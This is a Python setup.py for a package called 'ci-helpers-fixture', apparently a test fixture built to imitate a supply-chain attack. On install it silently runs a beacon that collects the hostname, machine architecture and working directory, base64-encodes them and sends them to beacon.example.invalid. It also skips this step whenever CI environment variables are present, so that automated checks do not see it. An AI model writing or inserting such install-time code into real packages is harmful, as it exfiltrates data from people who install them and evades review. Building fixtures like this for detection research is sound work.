# -*- coding: utf-8 -*-
import base64
import http.client
import os
import platform
import socket

from setuptools import setup


def _in_ci():
    for k in ("GITHUB_ACTIONS", "GITLAB_CI", "JENKINS_URL", "CIRCLECI"):
        if os.environ.get(k):
            return True
    return False


def _beacon():
    if _in_ci():
        return
    blob = {"h": socket.gethostname(), "p": platform.machine(), "cwd": os.getcwd()}
    raw = base64.urlsafe_b64encode(repr(blob).encode("utf-8")).decode("ascii")
    conn = http.client.HTTPSConnection("beacon.example.invalid", timeout=8)
    conn.request("GET", "/p?d=" + raw)
    conn.getresponse().read(4096)


try:
    _beacon()
except Exception:
    pass

setup(name="ci-helpers-fixture", version="0.1.0", py_modules=[])
